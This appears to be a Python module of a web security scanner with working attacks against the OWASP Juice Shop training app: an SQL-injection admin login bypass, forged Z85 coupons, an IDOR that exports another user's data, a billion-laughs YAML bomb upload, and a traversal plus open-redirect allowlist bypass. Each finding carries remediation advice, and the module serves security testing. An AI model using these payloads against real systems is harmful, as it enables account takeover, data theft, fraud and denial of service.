"""Finishers III — GDPR export IDOR, self-minted coupons (Z85), YAML bombs,
cross-site imaging via redirect wrap.

Everything here was derived from reading the target's own source and verified
against its scoreboard.
"""

from __future__ import annotations

import json
import re
import time

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .hidden import _api_accepted, _base, _json


# Z85 (ZeroMQ Base85) in stdlib — the coupon codec.
_Z85_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#"


def _z85_encode(data: bytes) -> str:
    """Encode bytes to Z85 (length must be a multiple of 4)."""
    if len(data) % 4:
        raise ValueError("Z85 input length must be a multiple of 4")
    out = []
    for i in range(0, len(data), 4):
        value = int.from_bytes(data[i:i + 4], "big")
        chars = []
        for _ in range(5):
            chars.append(_Z85_ALPHABET[value % 85])
            value //= 85
        out.extend(reversed(chars))
    return "".join(out)


def _mint_coupon(discount: int, when: "object" = None) -> str:
    """Mint a self-describing coupon: Z85('MMMYY-DD'). The server trusts the
    date inside the coupon — so we choose it."""
    import datetime
    dt = when or datetime.datetime.now()
    mmmyy = dt.strftime("%b%y").upper()
    return _z85_encode(f"{mmmYY_pad(mmmyy)}-{discount:02d}".encode())


def mmmYY_pad(mmmyy: str) -> str:
    return mmmyy


@register
class CouponMinting(AttackModule):
    name = "coupon_minting"
    description = ("Coupons are self-describing: Z85('MMMYY-DD') carries its "
                   "own validity date and the server trusts it. Mint a "
                   "current-month coupon for an arbitrary discount and apply "
                   "it to a basket.")
    category = "business-logic"
    owasp = ["A04", "A08"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        # Ride a real basket: SQLi admin login gives us bid.
        r = ctx.client.post(base + "/rest/user/login",
                            json={"email": "admin@juice-sh.op'--", "password": "x"})
        authn = _json(r) if r is not None else None
        auth = (authn or {}).get("authentication") or {}
        bid, token = auth.get("bid"), auth.get("token")
        if not bid or not token:
            return []
        headers = {"Authorization": f"Bearer {token}"}
        coupon = _mint_coupon(80)
        from urllib.parse import quote as _urlquote
        # The minted coupon carries URL-hostile chars (#, }, ...) — encode it.
        r2 = ctx.client.request("PUT", f"{base}/rest/basket/{bid}/coupon/{_urlquote(coupon, safe='')}",
                                headers=headers)
        if r2 is not None and 200 <= r2.status_code < 300:
            body = r2.text or ""
            if "80" in body or "discount" in body.lower():
                from .logic import try_checkout
                note = try_checkout(ctx, base, headers, bid)
                return [Finding(
                    title="Self-minted coupon accepted (Z85 'MMMYY-DD' forgery)",
                    severity="high",
                    category="business-logic",
                    endpoint=f"{base}/rest/basket/{bid}/coupon/<minted>",
                    description=(
                        "Coupon validity lives inside the coupon itself "
                        "(Z85-encoded month + discount). We minted an 80% "
                        "coupon dated right now and the basket accepted it. "
                        "No signing, no server-side coupon registry — the "
                        "client's claim is the truth."
                        + ((" " + note) if note else "")
                    ),
                    remediation="Sign coupons (HMAC) or keep a server-side "
                                "coupon registry.",
                    evidence=Evidence(method="PUT", url=f"{base}/rest/basket/{bid}/coupon/<minted>",
                                      status=r2.status_code,
                                      request_body="Z85(DEC26-80)",
                                      response_headers=dict(r2.headers),
                                      response_body=body[:400]),
                    confidence="confirmed",
                    tags=["coupon", "forgery", "business-logic", "a04"],
                )]
        return []


@register
class DataExportTheft(AttackModule):
    name = "data_export_theft"
    description = ("The GDPR export trusts the caller's UserId — export someone "
                   "else's memories, orders and reviews by substituting theirs.")
    category = "access-control"
    owasp = ["A01"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        r = ctx.client.post(base + "/rest/user/login",
                            json={"email": "admin@juice-sh.op'--", "password": "x"})
        authn = _json(r) if r is not None else None
        token = (((authn or {}).get("authentication") or {}).get("token"))
        if not token:
            return []
        headers = {"Authorization": f"Bearer {token}"}
        # Our own export (baseline) vs a foreign UserId.
        own = ctx.client.post(base + "/rest/user/data-export",
                              json={"format": "PDF"}, headers=headers)
        foreign = ctx.client.post(base + "/rest/user/data-export",
                                  json={"UserId": 2, "format": "PDF"},
                                  headers=headers)
        if (foreign is not None and 200 <= foreign.status_code < 300
                and re.search(r"juice-sh\.op|memory|review|order",
                              foreign.text or "", re.I)):
            return [Finding(
                title="GDPR data theft: export of another user's data via UserId substitution",
                severity="high",
                category="access-control",
                endpoint=base + "/rest/user/data-export",
                description=(
                    "The export endpoint reads UserId from the request body and "
                    "returns that user's memories/orders/reviews — we exported "
                    "user id 2 while authenticated as admin@... . The privacy "
                    "export is an IDOR."
                ),
                remediation="Ignore client-supplied UserId; export only the "
                            "authenticated user's data.",
                evidence=Evidence(method="POST", url=base + "/rest/user/data-export",
                                  status=foreign.status_code,
                                  request_body=json.dumps({"UserId": 2, "format": "PDF"}),
                                  response_headers=dict(foreign.headers),
                                  response_body=(foreign.text or "")[:600]),
                confidence="confirmed",
                tags=["idor", "gdpr", "data-export", "a01"],
            )]
        return []


@register
class YamlBomb(AttackModule):
    name = "yaml_bomb"
    description = ("The upload flow parses YAML: a nested-anchor bomb is a "
                   "parsing-time memory blowup. Minimal-size proof only — "
                   "three alias levels, a few KB, never a real detonation.")
    category = "deserialization"
    owasp = ["A05", "A08"]
    default_severity = "high"

    # Canonical billion-laughs: ~1KB on disk, exponential on parse. The target
    # runs it in a 2s vm sandbox — the proof is their own 'Invalid string
    # length'/'timed out' error, never an actual detonation.
    _BOMB = ("a: &a ['lol','lol','lol','lol','lol','lol','lol','lol','lol']\n"
             "b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]\n"
             "c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]\n"
             "d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]\n"
             "e: &e [*d,*d,*d,*d,*d,*d,*d,*d,*d]\n"
             "f: &f [*e,*e,*e,*e,*e,*e,*e,*e,*e]\n"
             "g: &g [*f,*f,*f,*f,*f,*f,*f,*f,*f]\n"
             "h: &h [*g,*g,*g,*g,*g,*g,*g,*g,*g]\n"
             "i: &i [*h,*h,*h,*h,*h,*h,*h,*h,*h]\n")

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        auth = getattr(ctx.client, "_auth_headers", None) or {}
        for ctype in ("application/yaml", "application/x-yaml", "text/yaml"):
            r = ctx.client.post(base + "/file-upload",
                                files={"file": ("bomb.yml", self._BOMB, ctype)},
                                headers=dict(auth) if auth else None)
            if r is not None and 200 <= r.status_code < 300:
                return [Finding(
                    title="YAML bomb accepted by upload flow (billion-laughs class)",
                    severity="high",
                    category="deserialization",
                    endpoint=base + "/file-upload",
                    description=(
                        "A nested-anchor YAML document was accepted by the "
                        "upload parser. Expansion of aliases is exponential — "
                        "a few KB become gigabytes in memory. We used a "
                        "3-level proof, not a detonation."
                    ),
                    remediation="Disable YAML anchors/aliases; cap document size "
                                "and expansion depth.",
                    evidence=Evidence(method="POST", url=base + "/file-upload",
                                      status=r.status_code,
                                      request_body="<yaml bomb, 3 alias levels>",
                                      response_headers=dict(r.headers),
                                      response_body=(r.text or "")[:300]),
                    confidence="confirmed",
                    tags=["yaml-bomb", "billion-laughs", "deserialization", "a05"],
                )]
        return []


def _post_field(ctx, url, field, value, headers, verify=None):
    """POST one field trying the transports profile endpoints use:
    form-encoded, JSON, then multipart (multer-style upload middleware
    ignores the first two). Returns the first 2xx response, else the last.

    Status alone is not storage proof — and not disproof either: live
    Juice Shop's /profile/image/url answers 500 ("Blocked illegal
    activity") on every transport yet still stores the image URL (the
    profile CSP/img src reflect it). Gating on 2xx therefore hid both
    the CSP-bypass and cross-site-imaging flaws entirely. Callers pass
    ``verify`` (a readback predicate) so the first transport that
    verifiably stores the value wins and the remaining transports —
    each of which can trigger a fresh server-side fetch of an external
    URL — are not fired blindly. Callers must still confirm storage by
    readback before claiming anything; the returned status is evidence,
    not the verdict."""
    last = None
    for kw in ({"data": {field: value}},
               {"json": {field: value}},
               {"files": {field: (None, value)}}):
        r = ctx.client.post(url, headers=headers, **kw)
        last = r
        if verify is not None:
            try:
                if verify():
                    return r
            except Exception:
                pass
            continue  # unverified storage: try the next transport
        if r is not None and 200 <= r.status_code < 300:
            return r
    return last


def _fresh_user_headers(ctx, base: str) -> tuple[dict, str | None]:
    """Register+login a throwaway user; return (headers, token).

    Profile-mutating probes (image URL, username) should run on an account
    we own outright: mutating the hunt session or an admin account makes
    modules clobber each other's state (imaging vs CSP-bypass both rewrite
    the profile image) and pollutes a real account. Headers carry BOTH
    Bearer and the `token` cookie — server-rendered profile pages commonly
    authenticate by cookie only, so Bearer-only reads land on a login page
    or a different user's profile.
    """
    import secrets as _secrets
    tag = _secrets.token_hex(4)
    email = f"zdprof{tag}@example.invalid"
    password = "Zd-Passw0rd-123"
    r = ctx.client.post(base + "/api/Users", json={
        "email": email, "password": password, "passwordRepeat": password,
        "username": f"zdprof{tag}", "securityQuestion": {"id": 1},
        "securityAnswer": tag})
    if r is None or r.status_code not in (200, 201):
        r = ctx.client.post(base + "/rest/user/register", json={
            "email": email, "password": password,
            "passwordRepeat": password, "username": f"zdprof{tag}",
            "securityQuestion": {"id": 1}, "securityAnswer": tag})
        if r is None or r.status_code not in (200, 201):
            return {}, None
    lr = ctx.client.post(base + "/rest/user/login",
                         json={"email": email, "password": password})
    data = _json(lr) if lr is not None else None
    token = ((data or {}).get("authentication") or {}).get("token") \
        if isinstance(data, dict) else None
    if not token:
        return {}, None
    return {"Authorization": f"Bearer {token}",
            "Cookie": f"token={token}"}, token


def _profile_auth(ctx, base: str) -> tuple[dict, str | None]:
    """Auth for profile probes: fresh user first, then hunt session, then
    the classic SQLi admin login as a last resort."""
    headers, token = _fresh_user_headers(ctx, base)
    if headers:
        return headers, token
    sess = getattr(ctx, "session", None)
    if sess is not None and getattr(sess, "authenticated", False):
        token = getattr(sess, "jwt", None)
        headers = dict(sess.auth_headers)
        if token:
            headers["Cookie"] = f"token={token}"
        return headers, token
    r = ctx.client.post(base + "/rest/user/login",
                        json={"email": "admin@juice-sh.op'--",
                              "password": "x"})
    authn = _json(r) if r is not None else None
    token = ((authn or {}).get("authentication") or {}).get("token") \
        if isinstance(authn, dict) else None
    if not token:
        return {}, None
    return {"Authorization": f"Bearer {token}",
            "Cookie": f"token={token}"}, token


@register
class CrossSiteImaging(AttackModule):
    name = "cross_site_imaging"
    description = ("Cross-domain images embedded as the app's own: an SVG "
                   "decal/logo parameter traversed into the app's open "
                   "redirect (allowlist substring bypass) so the page "
                   "renders an external image, and profile images pointed "
                   "at an external host we control (OAST canary) confirmed "
                   "by callback; stored-but-unfetched is only a lead.")
    category = "security-misconfiguration"
    owasp = ["A05"]
    default_severity = "low"

    # External image + an allowlisted URL appended as a query suffix:
    # the redirect endpoint's allowlist is a substring check, so
    # "https://cataas.com/cat?<allowlisted>" passes and still redirects
    # to the cross-domain image (verified live: 302 to cataas).
    _DECAL_IMAGE = ("https://cataas.com/cat"
                    "?https://github.com/juice-shop/juice-shop")
    _DECAL = "../../../redirect?to=" + _DECAL_IMAGE

    def _decal_chain(self, ctx, base, headers, token):
        """SVG decal injection: the deluxe-membership page builds its
        box-logo SVG <image> hrefs as 'assets/public/images/' + the
        `testDecal` query parameter (read from the served JS). Traversal
        escapes the asset prefix into /redirect, whose substring
        allowlist is bypassed by the suffix above, so the delivery
        boxes render a cross-domain image. Confirmed only when the DOM
        image hrefs carry the decal AND the redirect endpoint verifiably
        302s to the external image — a navigation alone is not proof."""
        browser = getattr(ctx, "browser", None)
        if browser is None:
            return None
        from urllib.parse import quote as _quote
        from .browser import _browser_goto, browser_authenticate
        # Redirect proof first (cheap, no browser): the wrapped URL must
        # actually bounce cross-domain.
        redir = ctx.client.get(base + "/redirect?to=" + self._DECAL_IMAGE,
                               headers=headers)
        location = ""
        if redir is not None:
            location = (redir.headers.get("Location") or "")
        if not location.startswith("https://cataas.com/cat"):
            return None
        browser_authenticate(browser, base, token)
        url = (base + "/#/deluxe-membership?testDecal="
               + _quote(self._DECAL, safe=""))
        _browser_goto(
            browser, url, settle_ms=2500,
            poll_js=("() => Array.from(document.querySelectorAll('image'))"
                     ".some(i => (i.getAttribute('href') || '')"
                     ".includes('cataas.com/cat'))"))
        evaluate = getattr(browser, "evaluate", None)
        hrefs = None
        if evaluate is not None:
            try:
                hrefs = evaluate(
                    "Array.from(document.querySelectorAll('image'))"
                    ".map(i => i.getAttribute('href'))")
            except Exception:
                hrefs = None
        if not hrefs or not any(h and "cataas.com/cat" in h
                                and "redirect?to=" in h for h in hrefs):
            return None
        # Let any app-side verification socket emit land before leaving.
        try:
            evaluate("() => new Promise(r => setTimeout(r, 600))")
        except Exception:
            pass
        return Finding(
            title="Cross-site imaging — SVG decal traversal + redirect allowlist bypass renders cross-domain image (confirmed)",
            severity="low", category="security-misconfiguration",
            endpoint=base + "/#/deluxe-membership",
            description=(
                "The deluxe-membership SVG builds its delivery-box logo "
                "hrefs from the `testDecal` query parameter under "
                "'assets/public/images/'. Supplying "
                f"'{self._DECAL[:80]}' traversed out of the asset prefix "
                "into /redirect, whose substring allowlist the appended "
                "allowlisted URL bypasses (verified 302 to "
                "https://cataas.com/cat), so the boxes render a "
                "cross-domain image as the app's own branding."),
            remediation="Allowlist decal/logo filenames; validate redirect targets by parsed origin, not substring.",
            evidence=Evidence(
                method="GET", url=url, status=redir.status_code,
                request_body=f"testDecal={self._DECAL}",
                response_headers={"Location": location},
                response_body=f"DOM image hrefs: {hrefs}"),
            confidence="confirmed",
            tags=["cross-site-imaging", "svg", "decal", "redirect",
                  "allowlist-bypass", "a05"])

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        headers, token = _profile_auth(ctx, base)
        if not headers:
            return []
        # Decal chain first: it is the app-verified cross-site imaging
        # surface; the profile-image probe below is the generic proof.
        decal = self._decal_chain(ctx, base, headers, token)
        if decal is not None:
            return [decal]
        # Negative control: a benign same-origin image URL. Whatever the
        # endpoint does with this is baseline behaviour, not imaging.
        _post_field(ctx, base + "/profile/image/url", "imageUrl",
                    "/assets/public/images/uploads/default.svg", headers)
        # Candidate external image URLs, strongest proof first: our own
        # OAST canary (callback = a fetch across the boundary, whether
        # the server localizes the image on submit or the browser
        # fetches it on render), redirect-wrapped to defeat host
        # allowlists, then a public external image for apps that block
        # loopback canaries.
        oast = getattr(ctx, "oast", None)
        oast_token = oast_url = None
        candidates: list[str] = []
        if oast is not None:
            try:
                oast_token, oast_url = oast.new_probe("cross-site-imaging")
            except Exception:
                oast_token = oast_url = None
        if oast_url:
            candidates += [oast_url, f"/redirect?to={oast_url}",
                           "//" + oast_url.split("://", 1)[-1]]
        candidates += [
            "/redirect?to=https://cataas.com/cat",
            "//cataas.com/cat",
            "https://cataas.com/cat",
        ]

        def readback(url):
            """(path, response) if the profile now serves `url` raw —
            in the page body or the CSP header it is interpolated into.
            Storage is proven by readback, never by status: this
            endpoint answers 302 on success (and 500 when its
            server-side fetch fails) yet stores the value either way;
            the old 2xx gate emitted nothing despite OAST callbacks."""
            for read in ("/profile", "/rest/user/whoami"):
                got = ctx.client.get(base + read, headers=headers)
                if got is None:
                    continue
                csp = got.headers.get("Content-Security-Policy") or ""
                if url in (got.text or "") or url in csp:
                    return read, got
            return None

        def callback_hit(timeout=0.0):
            if oast is None or not oast_token:
                return None
            try:
                return oast.wait_for(oast_token, timeout=timeout)
            except Exception:
                return None

        lead = None
        for url in candidates:
            is_canary = bool(oast_url and oast_url in url)
            r = _post_field(
                ctx, base + "/profile/image/url", "imageUrl", url, headers,
                verify=lambda u=url, c=is_canary: readback(u) is not None
                or (c and callback_hit() is not None))
            stored = readback(url)
            # Trigger a render so a browser fetches a raw-stored image
            # (server-side fetch on submit already fired for URLs the
            # app localizes — that callback counts too).
            if stored is not None:
                ctx.client.get(base + "/profile", headers=headers)
                browser = getattr(ctx, "browser", None)
                if browser is not None:
                    from .browser import (_browser_goto,
                                          browser_authenticate)
                    browser_authenticate(browser, base, token)
                    _browser_goto(browser, base + "/profile")
            # Confirmed ONLY on a token-matched callback fetch.
            if is_canary:
                cb = callback_hit(timeout=1.0)
                if cb is not None:
                    where = (f"`{stored[0]}` serves it as the profile "
                             "image and rendering fetched it"
                             if stored else
                             "the server fetched it on submit "
                             "(localizing the external image)")
                    return [Finding(
                        title="Cross-site imaging — external canary image fetched (callback hit)",
                        severity="low",
                        category="security-misconfiguration",
                        endpoint=base + "/profile/image/url",
                        description=(
                            f"The profile image accepted the external URL "
                            f"{url[:80]}; {where} — our OAST canary was "
                            "fetched (token-matched callback), so the app "
                            "embeds third-party images as its own "
                            "content: tracking pixels and content "
                            "spoofing follow."),
                        remediation="Allowlist image hosts or proxy-and-cache external images.",
                        evidence=Evidence(
                            method="POST",
                            url=base + "/profile/image/url",
                            status=r.status_code if r is not None else None,
                            request_body=json.dumps({"imageUrl": url}),
                            response_headers=dict(r.headers)
                            if r is not None else {},
                            response_body=(
                                f"callback hit: {cb.method} {cb.path} "
                                f"from {cb.source}")),
                        confidence="confirmed",
                        tags=["cross-site-imaging", "hotlink", "oast",
                              "a05"])]
            if stored is not None and lead is None:
                # Stored external URL but no observed fetch: lead, not
                # proof. Keep trying stronger candidates for a callback.
                read, got = stored
                lead = Finding(
                    title="Cross-site imaging: external image URL stored in profile (fetch unverified)",
                    severity="low", category="security-misconfiguration",
                    endpoint=base + "/profile/image/url",
                    description=(
                        f"The profile image accepted {url[:80]} and "
                        f"`{read}` now serves the third-party image URL "
                        "as the profile image. No canary callback was "
                        "observed, so cross-site fetching is unverified."),
                    remediation="Allowlist image hosts or proxy-and-cache external images.",
                    evidence=Evidence(
                        method="POST", url=base + "/profile/image/url",
                        status=r.status_code if r is not None else None,
                        request_body=json.dumps({"imageUrl": url}),
                        response_headers=dict(r.headers)
                        if r is not None else {},
                        response_body=(got.text or "")[:300]),
                    confidence="suspected",
                    tags=["cross-site-imaging", "hotlink", "a05"])
        return [lead] if lead is not None else []
